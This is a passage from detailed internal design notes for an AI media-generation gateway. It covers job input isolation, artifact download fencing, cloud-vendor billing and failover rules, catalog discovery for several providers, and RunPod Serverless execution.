(non-finite → 365, negative → 0, cap 36500) so the cutoff stays a valid SQLite int. The build summary carries `workflow_sha`
(template + explicit mapping, hashed before any injection — alias-wide stable across
seeds/prompts/job ids) and `pins_sha` (raw `fixed` + backend `bypass`, before image
sentinels become upload names — per backend), plus `pins` (the applied pin values),
via `adapters._stable_sha` (never raises). `pins` is stripped from the client job view
(`main._job_view`): pins are the alias's private setup. `_mark_done` serializes meta with
`default=str` so an odd value can never leave a job `running`. Pinned in `test_job_history.py`.
`suggest_mapping()` is only an auto-detect pre-fill. ComfyUI `/prompt`
rejections are translated to readable per-node errors (node title, class,
field, offending request param) via `_comfy_prompt_error`; raw body stays the
fallback. Artifact delivery: a `/view` 404 means "file absent" (probe on), any
OTHER status raises — a backend error must never silently shrink a delivery;
`output_ext` prefers the same-stem sibling but ships the reported file when the
sibling is missing; `output_cases` fetches a case ONCE and checks the detect
glob on the result; plain `output_globs` may accompany cases OR an
`output_node` as unconditional extras (the node's result stays authoritative:
an empty node still errors, never an extras-only delivery; globs WITHOUT a
node are the whole delivery). A relative `/view` path keeps its dirs as the
subfolder (`_view_params`). Two extension tables, on purpose: `_MIME_BY_EXT` is
both a label AND the set of bare string paths `_view_params` fetches (mirrored by
the RunPod worker's `ARTIFACT_EXTS`, pinned equal), while `_LABEL_ONLY_EXT`
(`.bvh`, `.json`) only labels files that already arrive by dict item or glob —
putting `.json` in the first would start delivering every JSON path a custom node
reports. An unlabelled extension falls back to `("application/octet-stream",
"image")`, which is how MotionBricks' `.bvh` + `.json` got drawn as broken `<img>`s
(`test_admin_live.LiveScriptInvariant.test_motion_extensions_are_files_not_images`).
The separate sample `mesh-face-retexture_api.json` uses the public
`GLBFaceRetexture` custom node, not the legacy standalone face workflow:
`files.input_mesh_path` maps to native `Load3DAdvanced.model_file` (node 1),
the required `images.reference_image` to `LoadImage.image` (node 2), and four
scalar controls to node 3. Native `FILE_3D` feeds preview 4 and authoritative
`SaveGLB` output 6 (`output_final`); preview 5 and `SaveImage` 8 consume only
the diagnostic comparison. `output_globs: ["GLB-Face-Retexture_Comparison_*.png"]`
adds that PNG without replacing or normalizing the GLB. No new gateway mechanism:
existing job-isolated uploads and node-plus-extras delivery handle the request.
The editable frontend counterpart keeps the native camera link, `model_file: "none"`
and a blank image selector. The native loader's empty choice is `none`, not `""`;
using a blank GLB default produces a stale choice in the alias editor. Uploaded
`files.input_mesh_path` replaces that sentinel. This is an independent
post-img2mesh, pre-rigging job on an original static single-mesh/single-primitive
textured GLB, not geometry reconstruction;
the corrected multi-primitive GLB is not a supported input for another pass.
Alias creation and live verification are operator steps, not sample-file side
effects. Client and installation contract: `docs/anima-versa-face-retexture.md`.
- A `required` IMAGE slot (`on_empty: required`) left empty while its loader names no file of its own is refused with 400 by `main._missing_required_image` before a job exists (mask slots say "paint the area to change"); before, ComfyUI opened its input DIRECTORY ("LoadImage: Is a directory") on the GPU box — `test_required_image_slot.py`.

UniRig runtime compatibility (2026-10-13, K12 RTX 3090): the isolated
`cumm 0.8.2+cu130torch2.11` / `spconv 2.3.8+cu130torch2.11` wheels omitted
`sm_86`, entering an NVRTC path whose bundled CCCL include layout, C++ dialect
and TensorView shims were incompatible. The fix is a matched official pair,
`spconv-cu126 2.3.8` / `cumm-cu126 0.7.11`, pinned in the node's source manifest
and the generated Pixi manifest/lock, not a gateway retry or a driver downgrade.
The K12 alias also pins node 8 (`UniRigLoadModel`) `precision: fp16`: `auto`
chooses BF16, unsupported by that pair. Numerical smoke compares a native
FP16 `SubMConv3d` against dense PyTorch convolution on the actual GPU; acceptance
must also execute the standalone alias with an unrigged quadruped GLB and
import the delivered FBX to check its armature and skin weights. No gateway
dispatch or artifact contract changes.
The original 11.7 MiB cat passed in 17.4 s after the repair: a 20,000-triangle
FBX with 27,902 weighted vertices, normalized weights and working deformation.
UniRig generated only three generic bones for this input; runtime success
does not imply an anatomically complete quadruped skeleton.

`normalize_delivery` (case mode, normalize-once flagged; it,
`validate_delivery` and `_check_glb_not_dummy` are PIL work and run via
`asyncio.to_thread`, never on the loop) V-flips
generic texture PNGs and — alias Output option `texture_format: jpeg` —
transcodes them to JPEG q90 (real alpha keeps PNG; ComfyUI has no JPEG export).
**Input isolation** (`upload_prefix` on `NormalizedRequest`, `upload_prefix_for`
+ `upload_slot_name`): EVERY uploaded input is named `gw_<job id>_<param>
.<ext>` — no two jobs share input state, ever. ComfyUI reads an input file at
EXECUTION time, so a shared name is a corruption window the gateway's one-slot
cap does NOT close (a poll timeout frees the slot while the prompt runs on) —
measured 2026-08: a client job was delivered another subject's mesh. A blank
prefix mints a random one; never add a shared fallback. `_upload_image` RAISES
on failure (silently keeping the intended name meant running on foreign bytes);
only `_upload_placeholder` is best-effort, because `gw_placeholder.png` is a
shared CONSTANT. `_cleanup_uploads` overwrites the job's inputs with that 72-byte
placeholder after a CLEAN success only (a timed-out prompt may still read them);
it never raises.
A failed run returns no `GenOutput`, so the job meta every cloud success carries would
be lost exactly when it is needed: `_create` therefore records each task on the REQUEST
(`NormalizedRequest.cloud_trace`, per-request so concurrent jobs cannot overwrite each
other) under the SAME keys the success meta uses — `cloud`, `cloud_task_id`, `endpoint`,
`request`, `tasks` — and `main._gen_fail_meta` puts them on the failed row.
`admin._cloud_table` then renders a failed run with no special case. Recording
from `_create` and not from each `_run` is what makes it unforgettable — Tripo's converts
and clips pass through there too; those carry a `role` and join `tasks` WITHOUT claiming
`cloud_task_id`/`endpoint`, which name the primary task on both paths. No `credits` is
ever guessed onto a failed row: only a poll knows what was consumed.
The job view puts the bill next to the Output heading (`admin._job_cost_text`): the
recorded figure in its OWN unit — wiro `cost_usd` (USD; its `consumed_credits` stays
None), Meshy/Tripo/LU `consumed_credits`, RunPod `cost_est_usd` marked as an estimate —
else, for a run that is not failed, the catalog price labelled "price list" (Venice and
NanoGPT record no per-task cost). `test_job_cost_line.py`.
`CloudTaskAdapter` (`cloud = True`, `serves_generation = True`) is the vendor-NEUTRAL
half of every cloud task backend — `MeshyAdapter` and `TripoAdapter` are subclasses,
and a third vendor is a subclass plus a pure module, not a second copy of the
~60 sites Meshy used to be wired into. It owns the in-flight slot (incl. the `finally`
decrement and `slot_held` for `_run_job`'s preclaimed slot), `generate()` (run → download every
`state.downloads` in order → thumbnail outside the rig endpoint → the job meta),
`_create` (serialise ONCE — to bytes, in a worker thread, like Meshy's body build: a
rigging body is ~93 MB of base64 and dumping it on the loop stalled every request —
size-scaled timeout ≈ 4 s/MiB — a 93 MB body once died on
the 30 s client timeout with an EMPTY `str(e)`), `_poll` (a 4xx, or a 200 whose BODY
refuses the task, is a verdict about the TASK: three IN A ROW → final; transport
errors, 5xx and 429 are about the SERVICE and get `disconnect_grace` — a poll-rate
429 must not end a task that is running and already paid for; every parsed poll feeds
the vendor's percentage to `ctx.note_progress` as step N/100 — `_note_cloud_progress`,
keyed by the `_CLOUD_JOB` ContextVar `generate()` sets per request and clears with
`None` at the end), `_download` → `_download_asset` (the artifact URL is the vendor's
DATA and is fetched from inside the LAN: `_checked_asset_url` refuses, on EVERY redirect
hop, anything but plain http(s), credentials in the URL, and a host that is or resolves
to a non-public address — except the (host, port) the operator configured as the
backend's own `url`/`media_url`, a LAN stub or proxy; not pinned, unlike
`main._fetch_ref_url`; the body is streamed under `_CLOUD_DOWNLOAD_MAX_BYTES`, 1 GiB; a
refusal is a final RuntimeError, never retried — `test_cloudtask.ArtifactUrlFence`, and
`tests/__init__.py` keeps the suite from doing DNS; NO auth
header: signed CDN urls, the bearer must not leak there; a dropped transfer or a 5xx
is retried — `_CLOUD_DOWNLOAD_ATTEMPTS`, 1/2/4 s backoff — because the GET is free
and assets.meshy.ai's CloudFront cuts bodies mid-transfer: measured 2026-10-15, 1 in 3
GETs of one 9 MB GLB, and with one try two paid meshes became failed jobs; a 4xx is
final at once; `test_cloudtask.ArtifactDownloadRetry`). When the tries run out,
`generate()` raises `CloudArtifactLost` (a RuntimeError — final, never failover), and
`main._billed_final_msg` says the task FINISHED and its files wait under the task id
instead of "may still be running (and billing)"
(`test_run_job_failover…test_a_lost_artifact_download_says_the_task_finished`).
A subclass supplies only `discover`, `_run` (build → create → poll, plus whatever
follow-up tasks the vendor needs, returning `RunResult`), `_task_request`,
`_task_body`, `_classify_create` (→ `nocredits`/`busy`/`server`/`rejected`/None),
`_task_id_of` and `_msg`. The kind seam `main`/`admin` ask instead of `== "meshy"`:
`cloud_kind(cand)` (the key its block sits under, None = ComfyUI candidate),
`cand_kind`/`backend_kind` (a candidate may run on a backend iff they are EQUAL —
backends are keyed `(name, type)`, so a bare-name match could hand a Meshy alias the
GPU box), `cloud_module(kind)`, `cloud_block(cand)` (a COPY — the request must not
write through into the stored candidate) and the derived `CLOUD_TYPES`/
`CLOUD_MODULES`. `NormalizedRequest.cloud` carries that block, and the vendor-neutral
`CloudNoCredits`/`CloudBusy` (the pre-Tripo `Meshy*` names and the `.meshy` request
field are gone — nothing stored carries them; the candidate's `meshy` KEY is the kind
and stays) have a `vendor` attribute that `main._fault_label`/`_gen_exhausted_msg` name.

`ArliAIImageAdapter` is the synchronous exception to the cloud-task HTTP loop:
it uses the same `arliai` candidate-kind/schema/editor seam, but subclasses
`BackendAdapter` rather than `CloudTaskAdapter`. It discovers authorized SDNext
checkpoint titles via `/sdapi/v1/sd-models`, then posts one `/v1/txt2img` request.
The pure `arliai.py` builder pins the checkpoint and bounds the image by
`max_image_pixels` (Core default 3,000,000); main preflights input errors as 400
before creating a job. JSON serialization/parsing, base64 and PIL verification run
in worker threads; real image bytes/MIME become ordinary `GenBlob` artifacts.
Only pre-submit connect/pool errors keep transport semantics; an uncertain submit,
HTTP rejection or malformed response is final, not another generation. No task id,
credits or upstream cancellation are invented. `CLOUD_TYPES` identifies generation
kinds, not billing: `CloudTaskAdapter.bills=True` and RunPod's `bills=True` produce
`BILLING_TYPES`; a flat-subscription ArliAI backend keeps the operator's paid flag.
Its LLM side reuses `OpenAIAdapter` with an explicit Core context rule.
Flat-subscription uncertain submits carry `create_unconfirmed` for diagnosis, but
`_billed_cloud_task` only recognizes `BILLING_TYPES`: the final job must not claim
a per-task bill for ArliAI. `test_run_job_failover.py` checks that this remains
final without self-retries or another candidate, alongside the paid-task guard.

**Composite accounts — `CompositeAccount`** (phase 8). NanoGPT, Venice, wiro and LU Labs
are ONE generic class, `adapters.CompositeAccount(BackendAdapter)`; `NanoGPTAdapter`,
`VeniceAdapter`, `WiroAdapter`, `LuLabsAdapter` are thin subclasses under the same names
and `ADAPTERS` keys, so `GEN_/CLOUD_/BILLING_TYPES` and `DYNAMIC_CATALOG_TYPES` are
unchanged. One account = one stored facet, one `type:name` bid, one key, one in-flight
pool, one snapshot; splitting it into a text and a media facet was rejected (double cap,
grants, and a chance to bill twice). The class owns: `_fetch_all` (text + media
`_fetch_snapshot` in one gather; Venice overrides it with its nine GETs + account info),
`discover` (pending keeps the published snapshot, failure clears every callable catalog
and keeps `display_media_catalogs`), `_publish_catalogs` (`TEXT_KINDS` → `_text`,
`mod.ENDPOINTS` → `_media` and the display copy), `adopt_state` (refused unless
`ACCOUNT_KEYS` match — wiro adds `media_url`; re-filters through `_refilter`: NanoGPT
re-normalizes text prices, Venice uses `VeniceTextAdapter._filtered`; `_adopt_account`:
Venice's `account_info`), `_composite_chat_dispatch` (per-vendor settings, each vendor
exactly as before: `CHAT_GATE=False` NanoGPT forwards every text-side call unchecked —
after a restart the route index is seeded from the persisted model cache, so a chat call
is routable BEFORE the first, slow snapshot and must work; `SNAPSHOT_503` wiro/LU: no
snapshot → 503 + Retry-After; Venice has none, so before its first snapshot a catalog id
is a 400 and a `models_extra` id is forwarded; `CHAT_ONLY` wiro/LU: chat paths only;
Venice: the path picks text/tts/embedding; an id outside that catalog and `models_extra`
→ 400), `generate`
(the account's own catalog check: a missing model OR an empty catalog is a
`mod.INPUT_ERROR` before any request — NanoGPT's media side used to skip it on an empty
catalog), `cancel` (→ media side) and `side_counts()` (distinct ids per side, published as
`catalog_sides` by `main._cloud_info` for the console). `main.run_generation`'s "not
discovered yet → 503" preflight covers every composite type (NanoGPT used to fall through
to a job its adapter refused). `test_composite_account.py`.

`NanoGPTAdapter` is the only registered `nanogpt` backend: its OpenAI text and
cloud-media protocol components share the same backend dictionary, injected
context and `nanogpt:<name>` accounting identity. All six discovery requests run
concurrently; one complete snapshot is published after both components settle
(they fetch through `_fetch_snapshot` without publishing). While a refresh is
PENDING the last complete snapshot stays published — a refresh takes up to a
minute on the direct host, and clearing at its start took chat and media out of
routing for ~a third of all time (2026-10-13, 30 s polls of ~11 s). A FAILED
refresh clears all metadata, so nothing the vendor did not just confirm validates
a paid submit after an error. State adoption requires the same account key and URL,
deep-copies metadata and reapplies changed filters.
The adapter retains `display_media_catalogs`, the last successful media snapshot,
for the console only. `generation_models_info(console=True)` keeps catalog-only
models and their forms visible during refresh or failure, marks them unavailable,
and disables Generate; ordinary API inventory and dispatch still require live
metadata and healthy discovery. This prevents a 30-second refresh or a text-catalog
timeout from silently erasing a selected 3D model. The display snapshot follows
the same account-identity and filter rules on adapter replacement.

`NanoGPTTextAdapter` inherits OpenAI dispatch, but discovers three dedicated
catalogs atomically: detailed text, TTS and embeddings. A failed catalog makes
the backend down rather than retaining partial inventory. The audio catalog
also returns music; only `text_to_speech` entries are callable speech models.
Legacy text filters never erase dedicated TTS/embedding inventories. Pricing is
normalized separately from generic OpenRouter parsing: text prompt/completion
are already USD/million, explicitly named cache-per-1k rates are multiplied by
1000, embedding input uses `per_million_tokens`, and character-priced TTS stays
unknown to the token-cost calculator. JSON/catalog normalization runs in workers.

`NanoGPTMediaAdapter` is an internal `CloudTaskAdapter` protocol component, not a
second backend type; candidate kind is `nanogpt`. Its image/video/3D catalogs
exclude explicit retexture-only entries and apply model filters.
Images deliver the documented synchronous OpenAI-compatible data array, or poll
a real Midjourney ID. Video and 3D share `/generate-video` and unified
`/video/status?requestId=…`. Accepted IDs are persisted before polling; uncertain
submits carry `create_unconfirmed`. Only pre-submit connect/pool errors permit
failover; an HTTP submit error, lost answer, malformed completion or asset failure
is final, so neither self-retry nor another candidate buys a duplicate generation.
Every path releases slots/progress; no USD-to-credit conversion is invented.
Image decoding verifies actual bytes/MIME and the requested count. Download auth
is absent except on the exact configured Sora content-proxy origin/path; that
initial request does not follow redirects, and CDN retrieval never gets its key.
Main preflights model/count/input errors before creating a job and leaves NanoGPT
video seconds intact. The OpenAI image shim does not invent workflow dimensions
for this kind, and retains native quality/format controls and strict counts.

`main._is_llm` and `_is_gen` overlap for catalog providers (`DYNAMIC_CATALOG_TYPES`).
`_llm_models` positively selects the current text/TTS/embedding inventory (plus explicit extras), so clearing
catalog metadata during refresh cannot turn cached image IDs into chat models.
Generation aliases still win; otherwise `_catalog_direct_candidates` builds
ephemeral candidates from current media metadata and runs them through the same
health/drain/sync/busy/quarantine ordering. No alias rows are generated.
`generation_models_info` and `generation_candidate` inject that inventory and
fresh alias metadata into the console. `/v1/models` exposes typed views, including
Venice `audio` and `asr`; `@image` covers direct media IDs without granting chat.
`@chat` expands chat aliases only for LLM request gates, not for media requests
sharing their names. Inventory checks consider both namespaces. `@backends` (all
LLM backends) covers a composite account's TEXT side only (`_composite_media`):
it used to open billed video/music via the prefixed id, the bare id and
`/v1/models`. Paid account media take `@image`, an alias/exact id, or the account
named one by one (the Users table lists composites as "cloud accounts", a kind
without a group token, so `_normalize_grants` never absorbs the name).
The generation request gate explicitly enables media grants; chat dispatch cannot
borrow `@image` through a colliding catalog ID/chat alias. Successful NanoGPT
discovery rebuilds the route index even when cached IDs are unchanged: typed
catalogs were absent when the restart (or mid-refresh) index was built.
Native file decoding uses the resolved candidate's current schema, including
direct video/audio uploads; an unavailable schema refuses the call instead of
dropping files before a later discovery could make the model callable.
The self-description routes (`/v1/generations/{alias}/schema`, `/loras`, `/loras/{name}`)
take `{alias:path}`: a catalog id has slashes (`wiro/google/nano-banana`), and a plain
segment 404ed EVERY catalog model. They resolve through `_gen_alias_cands` (store →
`image_models` → `_catalog_direct_candidates`, the `_gen_routes` order), and
`_schema_cand` attaches the live catalog row a stored alias does not hold — without it
a stored wiro/Venice alias described no fields (`test_wiro_lulabs_routing.py`).
For ComfyUI/RunPod aliases, `ComfyUIAdapter.discover()` caches `/object_info` widget
specs (`_field_specs`: combo `choices`, numeric `min`/`max`, `audio_upload`) off the
loop alongside `_node_types`, and `gen_alias_schema` enriches `params[]` (following
outgoing links from mapped primitive nodes while skipping `LoadAudio` file combos so
`ComfyUI/input/` filenames never leak into `choices`), fills `files[].accept` on audio
upload slots, and adds a standardized top-level `"tts"` semantic block (`adapters.tts_schema`)
for TTS aliases (and cloud TTS models). Live `/object_info/{cls}` fallbacks in
`_schema_field_specs` run only on enabled ComfyUI backends without a `backend_error`,
treat classes already in any candidate's `_node_types` (link-only nodes without widgets)
as known, and `ComfyUIAdapter.field_specs_for` aborts after the first
`httpx.TransportError` instead of spending a 5 s timeout per class on a dead host
(measured 2026-12-06: 12–18 s per schema call; `test_schema_field_specs_offline.py`).
The live probes run in parallel across backends under one total budget
(`_SCHEMA_LIVE_BUDGET_S`, 6 s; unfinished probes are cancelled): right after a restart a
dead box has no `backend_error` yet and costs a full transport timeout. `/v1/models` and `/v1/models/{id}` carry
optional `"task"` (`tts|music|stt|sfx` via `model_kinds.audio_task`) and `"local"`
(`true` for LAN ComfyUI/local backends, `false` for cloud/paid/managed hosts), so
music generators like `ACE-Step-1.5-XL` stored under legacy `text2audio` classify as
`music`/`audio` instead of `tts`. In `ComfyUIAdapter._apply_file_params`, input-dir
audio loaders (`LoadAudio`, `VHS_LoadAudioUpload`, or `audio_upload: true`) receive
the bare uploaded filename instead of an absolute `comfy_input_dir` path, and an
uploaded reference audio file overrides any mapped preset `voice` (dropping client
`params.voice` and neutralizing the workflow default safely against `/object_info`
combo choices/optionality) (`test_tts_discovery_schema.py`).

`store.migrate_nanogpt` moves legacy type/candidate blocks transactionally,
preserving encrypted secrets verbatim, caps and discovery caches. Name collisions
get `-media`/numeric suffixes instead of overwriting a text account. Its persisted
name map also normalizes old YAML on reload; different account profiles are not
automatically merged. Legacy alias-only references also reserve a noncolliding
identity, so a missing old profile cannot bind to another account. A later YAML
collision with a saved migration target is refused instead of reassigning it.
`load_config` publishes parsed configuration only after normalization succeeds.
Generation backends activate jobs without aliases, including through console
saves and YAML hot reload. `_activate_generation_jobs` retains the startup-only
job DB/blob paths even when initialization was deferred on a text-only gateway.


`WiroAdapter` (`type: wiro`) and `LuLabsAdapter` (`type: lulabs`) are composite
accounts on the NanoGPT pattern: an internal `OpenAIAdapter` subclass for chat and a
`CloudTaskAdapter` subclass for media share one bid/in-flight pool and publish one
snapshot (`text` + the media endpoints); a failed refresh clears callable catalogs
and keeps the display copy (both are `CompositeAccount` subclasses, see above).
`_composite_chat_dispatch` with `CHAT_ONLY`: chat paths only (speech/embeddings → 400), a non-chat id
is a 400, no snapshot yet → 503 + Retry-After. wiro discovery pages
`Tool/List` (public — no account headers) until a short page and asks the LLM
endpoint `/v1/models?limit=1000` (its default page is small). wiro chat sends
`api_key` verbatim (`KEY:SECRET` works there; the HMAC headers do not), the task API
signs. `WiroMediaAdapter._run`: the model's catalog metadata is attached before the
body is built (without it every value read as unknown) from `{**inputs, **params}` — main
validates in that order and always passes a blank `inputs.prompt`, so the reverse sent
a paid run WITHOUT a prompt given in params; the empty `{id}Url` of a `fileinput` is
a plain form field (as a file part it crashed every upload); code 96 (HTTP 200) →
`CloudTaskRetryable`, 97 → `CloudNoCredits`, a lost answer after the POST went out
→ final `RuntimeError` with `create_unconfirmed`; the task is polled by its
numeric task id (`{"taskid"}`), so the socket token never lands in an error or job row;
`Tool/List` pages until `total` (a server capping `limit` answers short pages that are
not the end; 200 pages at most); `totalcost` (USD) becomes `cost_usd`, never `consumed_credits`.
A cancelled job sends `Task/Kill` (shielded, 15 s) and records `stop_requested`.
`LuLabsTextAdapter` adds `stream: false` to a chat body without `stream` — LU
streams by default and the SSE body would have been parsed as JSON.
`LuLabsMediaAdapter._run`: uploads (`/files`, role per slot) → free quote → booking
with `max_credits` = quote and one `client_request_id`; an unreadable quote books
nothing. **The only sanctioned re-POST
of a paid submit in this repo**: a transport error or 5xx on `POST /jobs` is re-sent
with the SAME body and id (LU returns the job already booked), up to
`SUBMIT_ATTEMPTS`; then final with `create_unconfirmed`. Only the FIRST answer's
refusals map to failover classes, and a 429/5xx only when the body names LU's own
code (`rate_limited`, `credits_exhausted`, `model_unavailable`, …): a bare one may be a
proxy after LU booked, so it is re-sent with the same id. A refusal after an uncertain
attempt is final. The result is
fetched in `_run` (`/content` with the key, not followed; the redirect target without
it; job-JSON URLs as fallback, also when `/content` answers bytes that are no media),
sniffed, and handed to the base run as an in-memory
`lulabs-mem://` download — a per-instance download hook would mix concurrent jobs'
files. A lost result after the paid job is `CloudArtifactLost` (never failover-class).
Poll bodies are redacted before parsing (the job error lands on the job row).

`VeniceAdapter` (`type: venice`) is a `CompositeAccount`: its text side
`VeniceTextAdapter(OpenAIAdapter)` (OpenAI dispatch, `model_spec` pricing, `_filtered` with
`serverless_only`) and its `VeniceMediaAdapter` share `venice:<name>` slots.
Nine unique `/v1/models?type=...` GETs publish one atomic catalog snapshot; speech
and transcription job inventories reuse the TTS/ASR responses. Pending refreshes
retain the last complete snapshot; failures clear callable metadata but keep the
display-only media snapshot. Adoption requires the same URL/key and reapplies
filters. Text discovery accepts Venice's `type: text`, not Together's `chat`;
legacy chat/serverless flags affect only text. USD token pricing comes from
`model_spec.pricing`, including `cache_input`; TTS character rates stay unknown
to the token-cost calculator. Dispatch validates the selected protocol's catalog,
so an image/music/ASR ID cannot become a chat request — refused as a deliberate
`HTTPException(400)`, not a `VeniceInput` that `_dispatch_over` turned into a 502 plus
an "error" fault row against Venice for the client's mistake. A job on an alias
before the first snapshot (a key/URL change starts a fresh adapter) is a 503 with
`Retry-After`, not a 400 "model is unavailable". `venice.validate_request`,
`build_request` and `validate_image_dimensions` run under `_metadata_guard`: a
malformed catalog constraint (None/0 divisor, list for dict) is a `VeniceInput`
(400 before the paid POST), not a TypeError the preflight let through (500).
The prompt character limit is published, not just enforced: anima-verse sent 1551
characters to `qwen-edit-uncensored` (`promptCharacterLimit: 1500`, its siblings
10000) and got a bare "outside the model's text length bounds" 400 with no way to
learn the limit (2026-11-12). `venice.prompt_max_chars` reads the same `max_length` the
preflight enforces (None without a catalog row or with a malformed limit — never the
hub's fallback guess); `adapters.prompt_max_chars` dispatches to a cloud module that
implements it (others: None = unknown, no workflow read, so `/v1/models` can ask per
media id); `main._prompt_limit` takes the STRICTEST known limit over
`_media_price_pairs` (a failover onto that candidate refuses too) → schema
`prompt_limit` and `/v1/models` `prompt_max_chars`. The 400 now names length and limit.
The gateway never shortens a prompt — the client does.

An optional tenth GET, `/v1/api_keys/rate_limits`, publishes sanitized
`account_info` alongside discovery. `venice.normalize_account_info` trusts exact
`apiTier.isCharged` booleans, not model price, tier names or Pro web entitlement.
Explicit charged=true yields `credits`; confirmed charged=false plus permitted
access yields `included`; malformed/absent/failed information yields `unknown`.
Balance failures are isolated from catalog health, and clear old billing assurance.
Pending refresh keeps the prior snapshot; adoption deep-copies account state only
for the same URL/key. Bundled-credit amounts are USD-denominated and displayed
as credits at the documented 100:1 rate; cash and DIEM retain their own units.
`_billing_info` injects this account state into backend and model views. Console
markers `[C]`/`[I]`/`[?]` change labels, never routing values, including ES5 dynamic
chat filtering. Mixed-provider/account aliases cannot inherit one included route's
no-charge assurance. Scheduler paid tiers and quota behavior are unchanged.

Venice synchronous native image endpoints return base64 JSON or verified binary
images; multi-reference edits select `/image/multi-edit` with `modelId`.
Music/video/voice-changer queue once, persist `queue_id`, model and any private
download URL immediately, then POST retrieve until binary media or terminal JSON.
Private/URL results download without bearer/cookies, including redirects.
`complete` is deletion, NEVER cancellation, and runs only after valid local bytes
exist. Only connect/pool failures before submit permit failover; HTTP errors,
uncertain submissions, malformed results and post-submit poll/download failures
are final. Final is not fragile: retrieve and the artifact GET are free and
repeatable until `complete`, so `_retrieve` polls on through 429/5xx/transport
hiccups, malformed bodies, a JSON COMPLETED that carries no URL yet (public models
send the bytes on a later retrieve) and artifacts that fail validation (up to
`_CLOUD_DOWNLOAD_ATTEMPTS`), until `max_wait`; three 4xx/error bodies in a row and
a failed/unknown status are the verdicts. `_asset` retries transport errors and
5xx like `CloudTaskAdapter._download`. One hiccup used to fail a billed 30-minute
video. `_binary_blob` lets the CONTENT decide (ISO tracks, audio signatures, a WAV
whose `data` chunk the file holds — float WAV and streaming placeholder sizes
pass): a CDN's `binary/octet-stream`, no type or `video/quicktime` used to refuse a
valid paid file; a foreign family (text/html, application/pdf) still refuses.
Leading ID3v2 tags are skipped (`_id3_length`) before the signature is read — Venice
puts a C2PA manifest in one in front of ACE-Step's FLAC, and "starts with ID3 = MP3"
stored it as `audio.mp3`/`audio/mpeg`, which players decoded as crackling noise
(job ce2235a2, 2026-10-30); the stored bytes keep the tag. A
voice upload sent but unanswered is final (it may exist) — it used to escape as a
failover-class error and upload again. Cancellation preserves the paid trace and releases local slots without
claiming the vendor stopped. No balance or currency conversion is inferred from
generation results; account balances come only from the separate billing snapshot.
Speech jobs optionally upload a supported reference to `/audio/voices` before
speech generation; ASR uses multipart `/audio/transcriptions` and returns JSON/text
artifacts. Cloud audio uploads are job-namespaced and MIME aliases round-trip to
audio extensions explicitly instead of falling back to the mesh `.glb` suffix.
Console numeric-looking schema strings remain strings; JSON/text artifacts are
downloads, not image previews.


**The build/execute/deliver seam** (`ComfyUIAdapter.generate`). What used to be one
method is three steps so a second backend can reuse the first: `_build_prompt(req, io)`
→ `BuiltPrompt` (the final workflow after `_apply_mapping`/`_apply_lora_cascade`/
`_apply_fixed`/`_apply_bypass`, the mapping, the job summary, the input names written),
`_execute(req, built, client)` → `(outputs, fetch, extra_meta)` (submit and wait) and
`_deliver(req, wf, outputs, fetch)` (cases / node / globs, normalisation, validation —
every file read through `fetch(params)` → `(status, bytes)`, 404 = absent, exactly the
`/view` contract). Every backend I/O of the build sits behind a per-REQUEST `GenIO`
(`put_image`/`put_file`/`placeholder`/`name_refusal`/`input_ref`/`node_types`/
`cleanup`; never stored on the adapter — concurrent jobs must not share inputs):
`ComfyIO` is the old upload/`/object_info` code unchanged, `RunpodIO` collects inputs
into the `/run` payload. WHY a seam and not a copy: a local and a RunPod candidate of
one alias must run the SAME workflow, or one alias renders two different pictures
depending on where it ran — and nothing shows it, since every workflow is valid.
`tests/test_gen_build.py` pins the built workflow byte for byte against the pre-split
output.

### RunPod Serverless (`RunpodAdapter`)

`type: runpod` (subclass of `ComfyUIAdapter`, `bills = True`, `serves_generation`) runs
the alias's ComfyUI workflow on a RunPod Serverless endpoint. The build is ComfyUI's
(`_build_prompt` through `RunpodIO`), so mapping, pins, LoRA cascade, bypass and prune
behave identically; what differs is HOW it runs. `url` must be
`https://api.runpod.ai/v2/<endpoint id>` (`runpod_endpoint_id`; `_rp_check_url` refuses
anything else before a byte is sent, and the console refuses it on Save) because the API
key travels as a bearer header and may only ever reach api.runpod.ai. `BILLING_TYPES`
(derived from `bills`) makes `main.rebuild_backends` force `paid` like the cloud kinds —
the scheduler then reaches for RunPod only when no unpaid backend is free — and
`_execution_fault`-style bookkeeping treats it like a ComfyUI box: fail rate and the
exec-fault quarantine show for `comfyui` and `runpod` alike (`quarantined` changes
routing, so it must be visible), while the executor-watchdog and restart fields do not
exist for it (`restart()` raises).

**The job.** `_execute` serialises ONE payload in a worker thread —
`{"input": {"op": "prompt", workflow, inputs: [{name, b64}], deliver: {sibling_exts},
gw_job}, "policy": {executionTimeout: max_wait·1000, ttl: (max_wait+queue_max_s)·1000}}`
— and refuses above `_RP_INPUT_MAX` (9 MB of the 10 MB `/run` allows; base64 only, no
bucket upload in M1) BEFORE anything is billed. Inputs whose file names the worker's
`NAME_RE` would refuse (`upload_slot_name` keeps any `isalnum` character, unicode
letters included) fail in `RunpodIO.name_refusal` at build time, naming the param — the
alternative was a refusal inside the worker after `/run` was paid. Placeholder:
`gw_placeholder.png` is baked into the image (`placeholder()` returns the name, nothing
uploaded); node types come from the probe snapshot. `_submit` POSTs `/run`, `_poll_rp`
polls `/status/<id>`, `_cancel_settle` ends it. Status table: `COMPLETED` → the result;
`FAILED` → `RuntimeError` with the worker's text; `CANCELLED` → `ComfyPromptInterrupted`
(ends the job, no failover, no fault); `TIMED_OUT` with no `executionTime` → `CloudBusy`
(no worker ever took it, free, fails over) else the endpoint's execution timeout; a
`/status` 404 → the job expired at RunPod (ttl). Transport errors, 429, 5xx and an
unreadable 200 are about the SERVICE and get `disconnect_grace` of continuous failure; a
4xx three times in a row is a verdict about the job and ends in a cancel attempt (not a
bare raise — the job may still run). Progress: `IN_QUEUE` → "queued at RunPod"; a
worker's `output.step/steps` → the live bar.

**Two clocks** (`_poll_rp`): the queue phase is bounded by `queue_max_s` (default 300; a
still-queued job — no CUDA-13 host free — is cancelled, which is free, and fails over as
`CloudBusy`), and `max_wait` counts EXECUTION only, from the first `IN_PROGRESS`, like
RunPod's own `executionTimeout`; the hard end is `queue_max_s + max_wait` = the job's
ttl. Counted from submit, a cold start's queue plus image boot ate the execution budget
and the gateway gave up on a job RunPod would have let finish.

**Billing rules** — the point of the class; `main._billed_cloud_task` reads the trace
`_submit` writes into `req.cloud_trace` (`runpod`, `runpod_job_id`, `runpod_settled`,
`create_unconfirmed`) and its RunPod branch makes `_run_job` end the job instead of
failing over. A `/run` that was refused (connect error, 5xx, 429) created nothing →
normal failover. A `/run` whose answer was lost, or a 2xx without a readable id, sets
`create_unconfirmed` → FINAL, and that key wins in the predicate over any settled earlier
